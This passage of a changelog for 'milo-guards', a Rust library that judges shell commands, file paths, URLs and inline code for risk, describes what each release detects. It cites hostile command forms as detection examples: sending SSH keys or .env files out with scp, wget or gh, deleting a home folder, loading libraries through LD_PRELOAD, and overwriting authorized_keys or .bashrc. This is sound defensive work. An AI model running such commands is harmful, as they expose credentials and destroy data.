  pieces do not multiply the work. Code the reader stops on, or that has a
  syntax error, given to `node -e`, `python3 -c`, on an interpreter's input
  or in a here-document, is `unknown`, `runs code the guard does not read`,
  and `effect` is `Unknown`, with what the line does beside it kept.
- `milo-guards-script`: one budget for each piece of code, shared by its
  judgings on each set of the paths; code the reader stops on is
  `unreadable`, `takes too long to read`.
- `milo-guards-code`: a list of arguments to a program is built in time
  that grows with it, and a chain of assignments is followed to its end once
  for the chain; past some hundred links the reader's own work stops it.
- What changes for code that read before: code with a syntax error is not
  read for the acts beside the error. In the shell guard a line that was
  `delete` and `unknown` for such code is `unknown` alone; in the script
  guard it was `unreadable` already, and is so alone. Of some 28,000 files
  of real Python and JavaScript, 28 change: 22 of JavaScript with Flow
  types, an editor's backup of a half-written file, and 7 of runnable
  JavaScript the grammar does not read (private class fields after a line
  with no semicolon in `undici`, `export { _null as null }` in `zod`, and
  two more), in which the earlier reader found no file act. Code in syntax
  newer than the grammars know runs, and is not read either: Python 3.15's
  `lazy import` and `lazy from … import`, type parameter defaults (`def f[T
  = int]()`), JavaScript's `export { _null as null }`: such code is not
  read, as code past the length limit is not, and is `unknown` in the shell
  guard where an act in it was found before. This is a known limit; reading
  a tree with a few small errors beside them is possible later work. Two
  case lines of the script guard (`import shutil; shutil.rmtree('/home/me');
  if 1:`, and its JavaScript twin) no longer find the delete. Python with a
  long run of comment lines in or after a block, read with tree-sitter's
  log, is not read past the bytes handed (no real file has such a run); and
  valid code longer than a kilobyte or two is read with tree-sitter's log,
  since only the log sees two ways of reading the code that never part.

The reader of Python and JavaScript reads code of at most 3 KiB, a
deliberate limit of this release: `milo_guards_code::MAX_LEN` (and the
script guard's `MAX_LEN`, the same) is 3 KiB, where it was 64 KiB.

- Longer code is not read, before it is scanned or parsed: `read` gives an
  `Unread` act, `understand` says `NotUnderstood` and `parses` no. The
  script guard calls it `unreadable`, `is too long to read`; the shell
  guard calls the inline code of a line that long (`python3 -c`, `node -e`,
  an interpreter's input, a here-document) `unknown`, `runs code the guard
  does not read`, as it calls any code the reader does not read. A shell
  line's own limit stays 64 KiB.
- The limit bounds the cost of a reading whatever the scan before a parse
  makes of the code: within it, every costly shape measured costs at most
  0.16 s and 221 MB for a call, a judged piece of code or a shell line in a
  release build, and fits a thread of 1 MiB (the measurements are in
  `docs/design/code.md`, The length limit).
- Many real scripts are longer: of the corpora the limits were measured on,
  some three in five files of Python and one in three of JavaScript (up to
  64 KB) are, and the script guard no longer judges them act by act. No case
  line and no everyday answer changed: none holds code that long.

Answers that change, with no new rule and no change to the API: some
are more serious than 0.1.4's.

- `milo-guards-shell`: the command a program starts after its own
  options is judged as written: Windows' `conhost`, Windows Terminal's
  `wt` (each tab and pane), `psexec`, `PsExec64` and `paexec` (`elevated`
  too), `gsudo` with its own options, `nircmd`, `pcalua`, and rundll32's
  `ShellExec_RunDLL`, `FileProtocolHandler` and `RouteTheCall`; and on POSIX
  systems `toybox`, `tsp`, `nq`, `dbus-launch`, `dbus-run-session`,
  `xvfb-run`, `tini`, `dumb-init`, `runuser`, `sg`, `setpriv`, `numactl`,
  `cgexec`, `capsh`, `gosu`, `su-exec`, `chpst`, daemontools' `setuidgid`,
  `envuidgid`, `envdir`, `softlimit`, `setlock` and `pgrphack`,
  `flatpak-spawn`, `distrobox enter`, `toolbox run`, and a terminal
  emulator's `-e`, `-x` or `--`. An option the guard does not know given
  to `conhost`, `wt`, `psexec`, `gsudo`, `tsp`, `nq`, `dbus-launch`,
  `dbus-run-session`, `runuser`, `setpriv`, `numactl`, `cgexec`,
  `dumb-init`, `flatpak-spawn` or `toolbox run` makes the command
  `unreadable`. `Invoke-WmiMethod` and `Invoke-CimMethod` of
  `Win32_Process` `Create` are `unknown`, as `wmic process call create` is.
- `milo-guards-shell`: a command a program runs because the line names it
  in a variable, set in front of the program, with `env`, `export`,
  PowerShell's `$env:` or cmd's `set`, is read as a line and judged: git's
  `GIT_SSH_COMMAND`, `GIT_SSH`, pager, editor, external diff, askpass and
  proxy variables, `RSYNC_RSH`, `LESSOPEN`, `MANPAGER`, and the pager and
  editor variables of `crontab`, `visudo`, `systemctl` and systemd's other
  tools, `gh`, `aws`, `kubectl`, `bat`, `svn`, `hg` and OpenSSH. A value
  only known when it runs is `unknown`; PowerShell's `$null` removes the
  variable. psql's pager and editor are read on Windows lines too. A
  program is read with at most 64 values of its variables, and the
  readings share the bound of `npm_config_call`'s; past either, the line
  is `unreadable`.
- `milo-guards-shell`: so is a command an option names: OpenSSH's
  `ProxyCommand`, `LocalCommand` and `KnownHostsCommand` settings (for
  `ssh`, `scp`, `sftp`, `autossh`, `ssh-copy-id` and `sshfs`, with its
  `ssh_command`), `scp -S`, `sftp -S` and `-D`, `mosh --ssh`, git's `rebase
  -x`, `bisect run`, `grep -O`, `difftool -x`, `--upload-pack`,
  `--receive-pack` and `send-email`'s `--sendmail-cmd`, `--to-cmd`,
  `--cc-cmd` and `--header-cmd`, `sort --compress-program`, a `less`
  command with `!`, `rg --pre`, and `fd -x` and `-X`, whose command is
  judged as written. `git clone -c` is read as `git -c` is. A library
  OpenSSH is told to load (`-I`, `PKCS11Provider`, `SecurityKeyProvider`)
  is `unknown`. The `effect` of `fd -x rm` and of `less +'!rm x' f` is
  `Changes`.
- `milo-guards-shell`: the `effect` of a pattern that starts in a folder
  above every workspace folder is `ReadsOnly(Reach::Beyond)`, whatever its
  last name (`cat ~/work/*/.env`, `cat ../*/.git/config`, `Get-Content
  ~\dev\*\.env`); one that starts in a workspace folder is
  `ReadsOnly(Reach::Workspace)`, in a POSIX shell on Windows too.
- `milo-guards-url`: `home.arpa` itself is `local_address`, as the names
  under it are (RFC 8375).
- `milo-guards-shell`: no answer depends on the host the guard runs on.
  `effect_paths` orders and keeps the paths it lists by their parts as the
  system the line is for reads a path, then by how each is read, and
  `ReadPath`'s `Eq`, `Ord` and `Hash` read them so; the order can differ
  from 0.1.4's on every host (a path sorts by its parts as written, a `..`
  among them). The file `uv run` hands to Python and the file `bun run`
  runs are told by the guard's own reading of the word.
- `milo-guards-shell`: a program that installs a git hook, or sets
  `core.hooksPath`, is judged as that write is, from any folder of the
  workspace and through a package runner: `pre-commit install`, `lefthook
  install` and `simple-git-hooks` are `overwrite`, "writes to the
  repository's history"; `husky` and `husky install` are
  `system_settings`, "sets git config that runs a program", as `git config
  core.hooksPath` is; `pre-commit autoupdate` is `overwrite`, "writes to a
  file a tool runs on its own"; `pre-commit try-repo` of a remote
  repository is `run_downloaded`. `pre-commit run` is safe.
- `milo-guards-shell`: code a line runs without showing it is `unknown`:
  a function of a library `rundll32` runs (but those that start a program
  and `LockWorkStation`) and `pcalua -a x.dll`, "runs code from a library";
  `mshta` given anything but a file on this machine's disk, "runs code the
  guard does not read", or `run_downloaded` for one on another machine;
  `fc` (but `fc -l`), zsh's and ksh's `r` and PowerShell's
  `Invoke-History`, "runs commands from the shell's history"; and a program
  started with `LD_PRELOAD`, `LD_AUDIT` or `DYLD_INSERT_LIBRARIES`, "loads
  a library into the program". `sudo -e FILE` and `sudoedit FILE` edit the
  file as root, a write judged by where it lands, and the `effect` of `sudo
  -e /etc/hosts` is `Changes`. nircmd's own commands that change the
  registry, delete a file or shut the computer down are those findings,
  and `history -w FILE` writes the file.
- `milo-guards-shell`: in cmd, a `^"` outside quotes opens no quoted text,
  as cmd reads it, so the `&`, `&&`, `|` and redirects after it split the
  line into the commands cmd runs, each judged.
- `milo-guards-shell`: more spellings of a path are read for the file
  they name. In cmd, after a `cd` the guard cannot follow, a name that is a
  key in the home directory is read as that key, as in a POSIX shell and
  PowerShell (`%USERPROFILE%` is cmd's home). A
  working directory spelled as a long path (`\\?\C:\…`) is on the drive
  it names, so a path from that drive's own working directory lands there.
  `~+` is `$PWD`. A quoted or escaped `~` (`cat "~/../.env"`) is judged
  both as the home directory and as the name in the working directory the
  shell hands on, in an argument and in a redirect, and so is a `~` in a
  path inline Python or JavaScript reads, which they do not expand.
- `milo-guards-script`: a read of a path that starts with `~` is judged as
  the home directory's and as the name in the folder the code runs in
  (`./~/…`), since Python and JavaScript do not expand it.
- `milo-guards-core`: an administrative share of this machine
  (`\\localhost\C$\…`, `\\127.0.0.1\C$\…`, `\\::1\C$\…`, and as
  `\\?\UNC\…`) is placed on its disk as well as a share: `place` gives the
  more serious of the two, so a key on it is the key. `spelling::network`
  still calls it a share. The file guard's read of a key through one is
  `read_secret` beside `network_share`, and the shell guard's is
  `read_secret`, or `send_secret` for a sender.
- `milo-guards-script`: a read of a file on a network share is `unknown`,
  "opens a file on a network share".
- `milo-guards-shell`: on a Windows machine, a POSIX word that starts
  with a drive and a separator (`C:/Users/me`, `'C:\Users\me'`) is read as
  the Windows path, as Git Bash and MSYS2 read it, for every rule that
  places a path and in the inline code of such a line, so a delete, a read,
  a write or a send by that spelling is judged by where it lands. `cmd //c` and
  `cmd //k` in a POSIX line are `cmd /c` and `cmd /k`.
- `milo-guards-core`: `Resolver::named_secret` also gives core's own
  words for a key or a credential under a path the caller protects
  (`your SSH keys` for `~/.ssh/id_rsa` with `~/.ssh` protected), which
  `place` answers `Protected` for. A read of it is `read_secret` in the
  shell, file and script guards, a send `send_secret`, and the URL guard's
  `file:` reason is in core's words; a delete or a write keeps the
  protected finding.
- `milo-guards-shell`: every sender reads its words as the program is
  handed them, as the read rule does: a brace list the shell spells out
  (for `scp`, `rclone`, `aws s3 cp`, `gh gist create`, `mail -a`, `wget
  --post-file` and the other senders), the words of a `for` written out in
  place of its variable, and a Windows name with a stream or a trailing
  space or dot, each sent, are `send_secret` for a key. `gh
  release upload` and `release create` send their assets, and `gh`'s `-F`,
  `--notes-file`, `--body-file`, `api --input` and `api -F key=@FILE` the
  file they name.
- `milo-guards-shell`: a copy from another machine writes where it lands
  on this one: `scp` and `sftp` from `host:`, `rclone` from a remote, and
  `aws s3`, `gsutil` and `gcloud storage` from a bucket are `overwrite`
  for a destination such as `~/.ssh/authorized_keys` or `~/.bashrc`, as
  `rsync` already was. So are curl's `--output-dir`, aria2c's `-d` and
  `-o`, HTTPie's and xh's `-o`, `bitsadmin /transfer` and
  `Start-BitsTransfer -Destination`.
- `milo-guards-shell`: a line that holds a NUL is `unreadable`, "holds
  a NUL character", in every shell. A POSIX line that holds a C0 control
  character other than a tab and a line break (a carriage return only
  before a line feed), or DEL, is `unreadable`, "holds a control character
  a terminal acts on", wherever it stands in the line.
- `milo-guards-shell`: a file a program takes its words or its options
  from is read: `xargs -a FILE`, curl's `-K` and wget's `--config` and `-i`
  are `read_secret` for a key, and curl's `-K` and wget's `--config` are
  also `unknown`, "takes options from a file the guard does not read". `git
  show REV:path`, `git cat-file -p REV:path` and `git blame path` read that
  file. A script a shell or an interpreter runs by a path outside every
  workspace folder and temporary folder (`bash ~/.ssh/x`, `python3
  /opt/x.py`) is `unknown`, "runs a script outside the workspace"; a script
  in the workspace, `source` and an init script are judged as before.

## 0.1.4 (2026-11-22)

What the URL guard answers for a few `file:` URLs and odd spellings, nothing
a caller compiles against: a patch.

- `milo-guards-url` needs `url` 2.5.9 or newer. With an older `url` in the
  caller's lockfile, a `file:` URL with a host and a drive letter
  (`file://example.com/C:/Users/me/x`) lost its host: on a Windows machine
  it read as a local path, and the host was not judged. It is now `reads a
  file from another machine`, with the host's own findings, whatever the
  lockfile held. Such a URL was a finding before and after.
- With `url` 2.5.9, a URL of a scheme without a default port and a
  backslash after its port (`foo://example.com:80\9`) is `unreadable`, where
  it was `scheme`; and a `^` in a path is shown percent-encoded (`%5E`) in
  the target of a `credentials` finding.
- `url` 2.5.9 mends RUSTSEC-2026-0592, a stack overflow in `Url::origin()`.
  The guard never calls it, so no released version of the guard is affected.

## 0.1.3 (2026-11-21)

The pages on crates.io, nothing a caller compiles against or a guard answers.

- The README no longer says a command-line program is planned, with npm and
  Homebrew packages: the guards are a Rust library and ship no program.
- The crates are published by a workflow when the release tag is pushed,
  with no stored crates.io token (trusted publishing). This is the first
  release made that way.

## 0.1.2 (2026-11-07)

Lines the guards judged wrong, nothing a caller compiles against: a patch.
Each line below was safe, or slow, and is now judged as it reads.

- `milo-guards-shell`: an `alias` with a word only known when it runs
  (`alias x="$CMD"`) is `unknown`, and a call of it no longer slips through
  as an unknown bare name (#285).
- `milo-guards-shell`: the files `find` writes with `-fprint`, `-fprint0`,
  `-fls` and `-fprintf` are judged as a redirect's are, so
  `find . -fprint ~/.bashrc` is `overwrite` (#287).
- `milo-guards-shell`: `firejail`, `fakeroot`, `faketime`, `entr`, `bwrap`
  and `proot` run the command after their options, which is judged as
  written; `bwrap` and `proot` map the file system, so their lines are
  `unreadable` as well. `man -P CMD`, `man -H CMD` and fzf's
  `--preview CMD` hand a command to a shell, which is read; a key binding of
  fzf (`--bind`) is `unreadable` (#288).
- `milo-guards-core`: a write into a long wildcard pattern is placed in time
  linear in its parts; a line of 60 KB of `**/` took 15 s and takes a tenth
  of one (#286).
- `milo-guards-core`: the home directory, the sensitive places and the
  protected paths compare in either Unicode canonical spelling (`é` as one
  character, or `e` and a combining accent, as HFS+ keeps it), so the file
  guard's `write_protected` and the shell guard's findings hold for both
  (#290).
- `milo-guards-code`: code nested past the depth the reader walks is never
  `Understood` (#289).

## 0.1.1 (2026-11-05)

The pages on crates.io, nothing a caller compiles against or a guard answers.

- Each crate carries a README of its own (what it reads, how to depend on
  it, its example, compiled with the doctests), where every crate showed the
  workspace's; the front door `milo-guards` keeps that one.
- The README's logo is named by its absolute URL, so crates.io shows it.

## 0.1.0 (2026-11-05)

The first release, on crates.io as `milo-guards` with the guards behind it.

- `milo-guards-shell`: judges a shell line, POSIX shell, PowerShell or cmd,
  parsed with tree-sitter 0.26; `effect` says whether it only reads and
  where, `explain` how the line was read; inline Python and JavaScript are
  read with the `code` reader (feature `inline`, on by default).
- `milo-guards-file`: judges one read or write of a path.
- `milo-guards-url`: judges a URL by the host a parser reads, its scheme
  and its user-info.
- `milo-guards-secrets`: finds credentials and personal data in a text,
  with the spans to scrub, never the secret.
- `milo-guards-code`: reads Python and JavaScript for the acts the code is
  certain to do; not a guard.
- `milo-guards-core`: the `Paths` a call is judged against, `Protected`
  paths in the caller's words, `Assessment` and `Finding` with `instead`,
  the `RuleName` trait, and a test kit behind the `testing` feature.

Every guard keeps the contract: no I/O and no environment reads,
deterministic, no policy, what cannot be read is risky, never panics.
